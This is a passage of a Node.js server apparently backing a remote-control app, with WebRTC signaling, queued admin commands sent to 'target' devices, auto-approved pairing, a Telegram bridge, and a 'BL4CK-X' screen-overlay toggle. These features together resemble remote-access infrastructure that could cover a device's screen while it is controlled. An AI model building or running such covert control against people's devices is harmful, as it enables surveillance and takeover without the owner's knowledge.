}

function isDeviceAuthorizedForTarget(requesterId, targetDeviceId) {
  if (requesterId === targetDeviceId) return true;
  for (const pair of devicePairsById.values()) {
    if (pair.status !== "active") continue;
    if (
      (pair.controller_device_id === requesterId && pair.target_device_id === targetDeviceId) ||
      (pair.target_device_id === requesterId && pair.controller_device_id === targetDeviceId)
    ) {
      return true;
    }
  }
  return false;
}

app.get("/api/button-settings/:deviceId", requireDeviceAuth, (req, res) => {
  const idCheck = uuidSchema.safeParse(req.params.deviceId);
  if (!idCheck.success) return res.status(400).json({ error: "Invalid device ID." });
  const targetDeviceId = idCheck.data;
  if (!isDeviceAuthorizedForTarget(req.deviceId, targetDeviceId)) {
    return res.status(403).json({ error: "Not authorized to access this device's button settings." });
  }
  const existing = buttonSettingsByDeviceId.get(targetDeviceId);
  const settings = existing ? existing.button_settings : buildDefaultButtonSettings();
  return res.json({
    device_id: targetDeviceId,
    button_settings: settings,
    updated_at: existing?.updated_at || new Date().toISOString(),
  });
});

app.put("/api/button-settings/:deviceId", requireDeviceAuth, (req, res) => {
  const idCheck = uuidSchema.safeParse(req.params.deviceId);
  if (!idCheck.success) return res.status(400).json({ error: "Invalid device ID." });
  const targetDeviceId = idCheck.data;
  if (!isDeviceAuthorizedForTarget(req.deviceId, targetDeviceId)) {
    return res.status(403).json({ error: "Not authorized to modify this device's button settings." });
  }
  const incoming = req.body?.button_settings;
  if (!incoming || typeof incoming !== "object" || Array.isArray(incoming)) {
    return res.status(400).json({ error: "Invalid button_settings object." });
  }
  const sanitized = buildDefaultButtonSettings();
  for (const [buttonId, entry] of Object.entries(incoming)) {
    if (!Object.prototype.hasOwnProperty.call(ALLOWED_TARGET_BUTTONS, buttonId)) {
      return res.status(400).json({ error: `Invalid or disallowed button ID: ${buttonId}` });
    }
    if (!entry || typeof entry !== "object") {
      return res.status(400).json({ error: `Invalid configuration for button: ${buttonId}` });
    }
    const rawName = typeof entry.display_name === "string" ? entry.display_name.trim() : "";
    if (!rawName || rawName.length > 60) {
      return res.status(400).json({ error: `Display name for ${buttonId} must be 1–60 characters.` });
    }
    if (typeof entry.visible !== "boolean") {
      return res.status(400).json({ error: `Visibility flag for ${buttonId} must be boolean.` });
    }
    sanitized[buttonId] = {
      original_name: ALLOWED_TARGET_BUTTONS[buttonId],
      display_name: rawName,
      visible: entry.visible,
    };
  }
  const updatedAt = new Date().toISOString();
  buttonSettingsByDeviceId.set(targetDeviceId, {
    device_id: targetDeviceId,
    button_settings: sanitized,
    updated_at: updatedAt,
  });
  const payload = {
    type: "button_settings_updated",
    device_id: targetDeviceId,
    button_settings: sanitized,
    updated_at: updatedAt,
  };
  sendToDeviceSockets(targetDeviceId, payload);
  if (req.deviceId !== targetDeviceId) {
    sendToDeviceSockets(req.deviceId, payload);
  }
  return res.json({
    device_id: targetDeviceId,
    button_settings: sanitized,
    target_online: deviceSockets.has(targetDeviceId),
    updated_at: updatedAt,
  });
});

app.use((_req, res) => {
  res.status(404).json({ error: "Endpoint not found." });
});

app.use((err, _req, res, _next) => {
  if (err?.message === "CORS origin not permitted") {
    return res.status(403).json({ error: "Origin not permitted by CORS policy." });
  }
  logError("express", "Unhandled route error", { error: err?.message });
  return res.status(500).json({ error: "Internal server error." });
});

// ============================================================================
// 8. WEBSOCKET SIGNALING SERVER (SHARED HTTP SERVER & PORT)
// ============================================================================
const server = http.createServer(app);
const wss = new WebSocketServer({ server, path: "/ws", maxPayload: 1024 * 1024 });

const wsMessageSchema = z.object({
  type: z.enum([
    "ping",
    "session_join",
    "session_leave",
    "offer",
    "sdp_offer",
    "answer",
    "sdp_answer",
    "ice_candidate",
    "ice_restart",
    "renegotiate_request",
    "session_end",
    "connection_status",
    "pairing_request_ack",
    "admin_command",
    "admin_command_ack",
    "admin_command_result",
    "admin_command_cancel",
    "bl4ck_x_status",
  ]),
  session_id: z.string().uuid().optional(),
  request_id: z.string().uuid().optional(),
  target_device_id: z.string().uuid().optional(),
  seq: z.number().int().nonnegative().optional(),
  ts: z.number().optional(),
  payload: z.record(z.any()).optional(),
});

function getOrCreateSignalCache(sessionId) {
  let cache = sessionSignalCache.get(sessionId);
  if (!cache) {
    cache = {
      offer: null, // { fromDeviceId, sdp, type, createdAtMs }
      iceCandidates: new Map(), // dedupKey -> { fromDeviceId, payload, seq, createdAtMs }
      seqCounter: 0,
      updatedAtMs: Date.now(),
    };
    sessionSignalCache.set(sessionId, cache);
  }
  cache.updatedAtMs = Date.now();
  return cache;
}

function sendSignalingError(ws, code, message, sessionId = null) {
  try {
    ws.send(
      JSON.stringify({
        type: "signaling_error",
        code,
        message,
        session_id: sessionId,
        ts: Date.now(),
      })
    );
  } catch {
    // Ignore write failure on closing socket
  }
}

wss.on("connection", (ws, req) => {
  ws.isAlive = true;
  ws.joinedSessions = new Set();

  ws.on("pong", () => {
    ws.isAlive = true;
  });

  ws.on("error", (err) => {
    logError("ws", "Socket error", { deviceId: ws.deviceId, error: err.message });
  });

  try {
    const reqUrl = new URL(req.url || "/", "http://localhost");
    const queryToken = reqUrl.searchParams.get("token");
    const headerAuth = req.headers.authorization || "";
    const bearerToken = headerAuth.startsWith("Bearer ") ? headerAuth.slice(7).trim() : null;
    const token = queryToken || bearerToken;
    const deviceId = reqUrl.searchParams.get("device_id");

    const claims = verifyDeviceToken(token);
    if (!claims || !deviceId || claims.device_id !== deviceId) {
      ws.close(4003, "Unauthorized device socket");
      return;
    }

    const device = ensureDeviceRecord(deviceId, { hardware_fingerprint: claims.fp_hash });
    if (device.is_revoked) {
      ws.close(4003, "Revoked device");
      return;
    }

    ws.deviceId = deviceId;
    device.is_online = true;
    device.last_seen_at = new Date().toISOString();

    if (!deviceSockets.has(deviceId)) deviceSockets.set(deviceId, new Set());
    deviceSockets.get(deviceId).add(ws);

    ws.send(
      JSON.stringify({
        type: "connection_status",
        status: "connected",
        device_id: deviceId,
        server_time: device.last_seen_at,
      })
    );

    // Immediately deliver queued offline/pending pairing requests when Target connects or reconnects
    const nowConnectMs = Date.now();
    const pendingForDevice = [];
    for (const r of connectionRequestsById.values()) {
      if (
        r.target_device_id === deviceId &&
        ["pending", "delivered"].includes(r.status) &&
        new Date(r.expires_at).getTime() > nowConnectMs
      ) {
        pendingForDevice.push(buildEnrichedConnectionRequest(r));
        notifyControllerOfRequestStatus(r);
      }
      if (
        r.controller_device_id === deviceId &&
        ["pending", "delivered"].includes(r.status) &&
        new Date(r.expires_at).getTime() > nowConnectMs
      ) {
        ws.send(
          JSON.stringify({
            type: "pairing_request_status",
            request_id: r.id,
            request_status: mapRequestStatus(r.status),
            target_online: Boolean(
              deviceSockets.has(r.target_device_id) || isDeviceCurrentlyReachable(r.target_device_id)
            ),
            auto_approve_enabled: Boolean(devicesById.get(r.target_device_id)?.auto_approve_enabled),
            countdown_seconds: Number(r.countdown_seconds || AUTO_APPROVE_COUNTDOWN_SECONDS),
            request: buildEnrichedConnectionRequest(r),
          })
        );
      }
    }
    if (pendingForDevice.length > 0) {
      pendingForDevice.sort((a, b) => new Date(b.created_at).getTime() - new Date(a.created_at).getTime());
      ws.send(
        JSON.stringify({
          type: "pending_pairing_requests",
          requests: pendingForDevice,
        })
      );
      for (const reqItem of pendingForDevice) {
        ws.send(
          JSON.stringify({
            type: "pairing_request",
            request: reqItem,
          })
        );
      }
    }

    // Reconnect Sync: push latest persisted BL4CK-X configuration/status & pending commands on socket connect
    for (const sess of remoteSessionsById.values()) {
      if (!["requested", "approved", "active"].includes(sess.status)) continue;
      if (sess.controller_device_id !== deviceId && sess.target_device_id !== deviceId) continue;
      const cfg = bl4ckXConfigByDeviceId.get(sess.target_device_id);
      if (cfg) {
        ws.send(
          JSON.stringify({
            type: "bl4ck_x_status",
            session_id: sess.id,
            from_device_id: sess.target_device_id,
            payload: {
              device_id: sess.target_device_id,
              bl4ck_x_active: Boolean(cfg.bl4ck_x_active),
              overlay_text: cfg.overlay_text,
              bl4ck_x_overlay_text: cfg.overlay_text,
              status: cfg.bl4ck_x_active ? "BL4CK-X Active" : "BL4CK-X Inactive",
              reason: "reconnect_sync",
              updated_at: cfg.updated_at,
            },
          })
        );
      }
    }
    for (const cmd of adminCommandsById.values()) {
      if (cmd.target_device_id !== deviceId) continue;
      if (expireStaleCommandIfNeeded(cmd, nowConnectMs)) continue;
      if (["CREATED", "QUEUED", "SENT", "DELIVERED"].includes(cmd.execution_status)) {
        if (!cmd.sent_at) cmd.sent_at = new Date(nowConnectMs).toISOString();
        cmd.execution_status = "SENT";
        cmd.status = "sent";
        cmd.updated_at = new Date(nowConnectMs).toISOString();
        ws.send(
          JSON.stringify({
            type: "admin_command",
            session_id: cmd.session_id,
            from_device_id: cmd.controller_device_id,
            payload: cmd,
          })
        );
      }
    }

    ws.on("message", (raw) => {
      try {
        const now = Date.now();
        const recent = (wsRateWindow.get(deviceId) || []).filter((t) => now - t < 10_000);
        if (recent.length >= 400) {
          sendSignalingError(ws, "ERR_WS_RATE_LIMIT", "WebSocket rate limit exceeded");
          return;
        }
        recent.push(now);
        wsRateWindow.set(deviceId, recent);

        const parsedJson = JSON.parse(raw.toString("utf8"));
        const validated = wsMessageSchema.safeParse(parsedJson);
        if (!validated.success) {
          sendSignalingError(ws, "ERR_WS_INVALID_FORMAT", "Invalid signaling message format");
          return;
        }

        const msg = validated.data;
        ws.isAlive = true;
        device.is_online = true;
        device.last_seen_at = new Date(now).toISOString();

        if (msg.type === "ping") {
          ws.send(
            JSON.stringify({
              type: "pong",
              ts: now,
              client_ts: msg.ts || msg.payload?.ts || null,
            })
          );
          return;
        }

        if (msg.type === "pairing_request_ack") {
          const ackRequestId = msg.request_id || msg.payload?.request_id;
          const targetReq = ackRequestId ? connectionRequestsById.get(ackRequestId) : null;
          if (targetReq && targetReq.target_device_id === deviceId && ["pending", "delivered"].includes(targetReq.status)) {
            markPairingRequestDelivered(targetReq, "ws_ack");
          }
          return;
        }

        if (!msg.session_id) {
          sendSignalingError(ws, "ERR_MISSING_SESSION", "Missing session_id");
          return;
        }

        const session = remoteSessionsById.get(msg.session_id);
        if (!session || !["requested", "approved", "active"].includes(session.status)) {
          sendSignalingError(ws, "ERR_SESSION_INACTIVE", "Session is not active", msg.session_id);
          return;
        }

        const peerId =
          session.controller_device_id === deviceId
            ? session.target_device_id
            : session.target_device_id === deviceId
              ? session.controller_device_id
              : null;

        if (!peerId) {
          sendSignalingError(ws, "ERR_UNAUTHORIZED_SESSION", "Unauthorized session relay", msg.session_id);
          return;
        }

        const targetDeviceId = msg.target_device_id || peerId;
        if (targetDeviceId !== peerId) {
          sendSignalingError(ws, "ERR_UNAUTHORIZED_PEER", "Target peer mismatch", msg.session_id);
          return;
        }

        if (msg.type === "session_join") {
          ws.joinedSessions.add(msg.session_id);
          if (!sessionParticipants.has(msg.session_id)) {
            sessionParticipants.set(msg.session_id, new Set());
          }
          sessionParticipants.get(msg.session_id).add(deviceId);
          const peerOnline = deviceSockets.has(peerId);
          const peerJoined = sessionParticipants.get(msg.session_id).has(peerId);

          ws.send(
            JSON.stringify({
              type: "connection_status",
              session_id: msg.session_id,
              status: "joined",
              peer_device_id: peerId,
              peer_online: peerOnline,
              peer_joined: peerJoined,
              ts: now,
            })
          );

          sendToDeviceSockets(peerId, {
            type: "connection_status",
            session_id: msg.session_id,
            from_device_id: deviceId,
            status: "peer_joined",
            peer_device_id: deviceId,
            peer_online: true,
            peer_joined: true,
            ts: now,
          });

          // Replay any buffered offer or ICE candidates sent within last 60s before peer joined
          const cache = sessionSignalCache.get(msg.session_id);
          if (cache) {
            if (cache.offer && cache.offer.fromDeviceId === peerId && now - cache.offer.createdAtMs < 60_000) {
              ws.send(
                JSON.stringify({
                  type: cache.offer.type,
                  session_id: msg.session_id,
                  from_device_id: peerId,
                  payload: { sdp: cache.offer.sdp },
                })
              );
            }
            for (const entry of cache.iceCandidates.values()) {
              if (entry.fromDeviceId === peerId && now - entry.createdAtMs < 60_000) {
                ws.send(
                  JSON.stringify({
                    type: "ice_candidate",
                    session_id: msg.session_id,
                    from_device_id: peerId,
                    seq: entry.seq,
                    payload: entry.payload,
                  })
                );
              }
            }
          }
          return;
        }

        if (msg.type === "session_leave") {
          ws.joinedSessions.delete(msg.session_id);
          sessionParticipants.get(msg.session_id)?.delete(deviceId);
          sendToDeviceSockets(peerId, {
            type: "connection_status",
            session_id: msg.session_id,
            from_device_id: deviceId,
            status: "peer_left",
            peer_device_id: deviceId,
            peer_online: deviceSockets.has(deviceId),
            peer_joined: false,
            ts: now,
          });
          return;
        }

        if (msg.type === "offer" || msg.type === "sdp_offer") {
          const sdp = msg.payload?.sdp;
          if (!sdp) {
            sendSignalingError(ws, "ERR_EMPTY_SDP", "Offer SDP payload is empty", msg.session_id);
            return;
          }
          const cache = getOrCreateSignalCache(msg.session_id);
          cache.offer = { fromDeviceId: deviceId, sdp, type: msg.type, createdAtMs: now };
        } else if (msg.type === "answer" || msg.type === "sdp_answer") {
          if (session.status === "approved" || session.status === "requested") {
            session.status = "active";
          }
        } else if (msg.type === "ice_candidate") {
          const candidateStr = msg.payload?.candidate;
          if (!candidateStr) return;
          const sdpMid = String(msg.payload?.sdpMid || "");
          const sdpMLineIndex = Number(msg.payload?.sdpMLineIndex ?? 0);
          const dedupKey = `${deviceId}|${sdpMid}|${sdpMLineIndex}|${candidateStr}`;
          const cache = getOrCreateSignalCache(msg.session_id);
          if (cache.iceCandidates.has(dedupKey)) {
            return; // Deduplicate repeated trickle candidates
          }
          cache.seqCounter += 1;
          cache.iceCandidates.set(dedupKey, {
            fromDeviceId: deviceId,
            seq: msg.seq ?? cache.seqCounter,
            payload: msg.payload || {},
            createdAtMs: now,
          });
          if (cache.iceCandidates.size > 160) {
            const oldestKey = cache.iceCandidates.keys().next().value;
            cache.iceCandidates.delete(oldestKey);
          }
        } else if (msg.type === "ice_restart" || msg.type === "renegotiate_request") {
          const cache = sessionSignalCache.get(msg.session_id);
          if (cache) {
            cache.offer = null;
          }
        } else if (msg.type === "admin_command_ack" || msg.type === "admin_command_result") {
          const cmdId = msg.payload?.id || msg.payload?.command_id;
          const existing = cmdId ? adminCommandsById.get(cmdId) : null;
          if (existing && existing.target_device_id === deviceId && existing.execution_status !== "CANCELLED") {
            const nowIso = new Date(now).toISOString();
            const nextExec = toStandardExecutionStatus(msg.payload?.execution_status || msg.payload?.status);
            if (!existing.sent_at) existing.sent_at = nowIso;
            if (!existing.delivered_at) existing.delivered_at = nowIso;
            if (!existing.received_at) existing.received_at = nowIso;
            if (nextExec === "PROCESSING" && !existing.processing_at) existing.processing_at = nowIso;
            if (!["SUCCEEDED", "FAILED", "REJECTED", "PERMISSION_REQUIRED", "UNSUPPORTED", "TIMEOUT", "CANCELLED"].includes(existing.execution_status)) {
              existing.execution_status = nextExec;
              existing.status = String(msg.payload?.status || nextExec).toLowerCase();
              if (msg.payload?.message) existing.message = String(msg.payload.message);
              if (msg.payload?.error_code) existing.error_code = String(msg.payload.error_code);
              if (msg.payload?.error_message) existing.error_message = String(msg.payload.error_message);
              if (msg.payload?.result_data && typeof msg.payload.result_data === "object") {
                existing.result_data = msg.payload.result_data;
                existing.response_data = msg.payload.result_data;
              }
              if (["SUCCEEDED", "FAILED", "REJECTED", "PERMISSION_REQUIRED", "UNSUPPORTED", "TIMEOUT", "CANCELLED"].includes(nextExec)) {
                existing.executed_at = nowIso;
              }
              existing.updated_at = nowIso;
              if (existing.module === "bl4ck_x" && nextExec === "SUCCEEDED") {
                const prevCfg = bl4ckXConfigByDeviceId.get(deviceId);
                const inferredActive =
                  existing.action === "BL4CK_X_ON"
                    ? true
                    : existing.action === "BL4CK_X_OFF"
                      ? false
                      : existing.result_data?.bl4ckXActive !== undefined
                        ? String(existing.result_data.bl4ckXActive) === "true"
                        : Boolean(prevCfg?.bl4ck_x_active);
                const confirmedOverlayText = existing.result_data?.bl4ckXOverlayText
                  ? sanitizeBl4ckXOverlayText(existing.result_data.bl4ckXOverlayText, prevCfg?.overlay_text || BL4CK_X_DEFAULT_OVERLAY_TEXT)
                  : prevCfg?.overlay_text || BL4CK_X_DEFAULT_OVERLAY_TEXT;
                upsertBl4ckXConfig(deviceId, {
                  bl4ck_x_active: inferredActive,
                  overlay_text: confirmedOverlayText,
                  updated_at: nowIso,
                });
                persistStateToDisk();
              }
            }
          }
        } else if (msg.type === "session_end") {
          session.status = "ended";
          session.ended_at = new Date(now).toISOString();
          session.end_reason = "peer_disconnected";
          sessionSignalCache.delete(msg.session_id);
          sessionParticipants.delete(msg.session_id);
        }

        const delivered = sendToDeviceSockets(peerId, {
          type: msg.type,
          session_id: msg.session_id,
          from_device_id: deviceId,
          seq: msg.seq,
          payload: msg.payload || {},
        });

        if (delivered === 0 && (msg.type === "offer" || msg.type === "sdp_offer" || msg.type === "ice_restart")) {
          sendSignalingError(
            ws,
            "PEER_OFFLINE",
            "Target peer WebSocket is currently offline; signaling buffered briefly for reconnect.",
            msg.session_id
          );
        }
      } catch (err) {
        logError("ws", "Message handling error", { deviceId, error: err.message });
        sendSignalingError(ws, "ERR_WS_INTERNAL", err.message || "Signaling handling error");
      }
    });

    ws.on("close", () => {
      const set = deviceSockets.get(deviceId);
      if (set) {
        set.delete(ws);
        if (set.size === 0) {
          deviceSockets.delete(deviceId);
          wsRateWindow.delete(deviceId);
          device.is_online = false;
          device.last_seen_at = new Date().toISOString();
          for (const r of connectionRequestsById.values()) {
            if (r.target_device_id === deviceId && ["pending", "delivered"].includes(r.status)) {
              notifyControllerOfRequestStatus(r);
            }
          }
          for (const sessId of ws.joinedSessions || []) {
            sessionParticipants.get(sessId)?.delete(deviceId);
            const sess = remoteSessionsById.get(sessId);
            if (sess) {
              const otherId =
                sess.controller_device_id === deviceId ? sess.target_device_id : sess.controller_device_id;
              sendToDeviceSockets(otherId, {
                type: "connection_status",
                session_id: sessId,
                from_device_id: deviceId,
                status: "peer_offline",
                peer_device_id: deviceId,
                peer_online: false,
                peer_joined: false,
                ts: Date.now(),
              });
            }
          }
        }
      }
    });
  } catch (err) {
    logError("ws", "WebSocket handshake failure", { error: err.message });
    ws.close(1011, "Internal server error");
  }
});

const wsHeartbeatInterval = setInterval(() => {
  for (const ws of wss.clients) {
    if (ws.isAlive === false) {
      ws.terminate();
      continue;
    }
    ws.isAlive = false;
    ws.ping();
  }
}, 25_000).unref();

// ============================================================================
// 9. SERVER STARTUP & GRACEFUL SHUTDOWN
// ============================================================================
export function startServer(port = PORT, host = HOST) {
  return new Promise((resolve) => {
    server.listen(port, host, () => {
      const addr = server.address();
      logInfo("server", `ALH-Z Remote automatic backend listening on ${host}:${addr?.port || port}`);
      if (process.env.ALHZ_DISABLE_BOT_POLLING !== "1") {
        telegramBridge.start();
      }
      resolve(addr);
    });
  });
}

export async function stopServer() {
  clearInterval(wsHeartbeatInterval);
  telegramBridge.stop();
  for (const ws of wss.clients) {
    try {
      ws.close(1001, "Server shutting down");
    } catch {
      // Ignore socket close error
    }
  }
  await new Promise((resolve) => server.close(() => resolve()));
}

export {
  app,
  server,
  wss,
  telegramBridge,
  devicesById,
  deviceIdByPermanentPairCode,
  pairingTokensById,
  connectionRequestsById,
  devicePairsById,
  approvalAuditLogs,
  persistStateToDisk,
};

const isDirectExecution =
  process.argv[1] && path.resolve(process.argv[1]) === fileURLToPath(import.meta.url);

if (isDirectExecution && process.env.ALHZ_DISABLE_AUTO_LISTEN !== "1") {
  startServer(PORT, HOST);
}

async function gracefulShutdown(signal) {
  logInfo("shutdown", `Received ${signal}. Closing server gracefully...`);
  await stopServer();
  logInfo("shutdown", "HTTP & WebSocket server closed cleanly.");
  process.exit(0);
}

if (isDirectExecution) {
  process.on("SIGTERM", () => gracefulShutdown("SIGTERM"));
  process.on("SIGINT", () => gracefulShutdown("SIGINT"));
  process.on("unhandledRejection", (reason) => {
    logError("process", "Unhandled Promise Rejection", { reason: String(reason) });
  });
  process.on("uncaughtException", (err) => {
    logError("process", "Uncaught Exception", { error: err.message });
  });
}
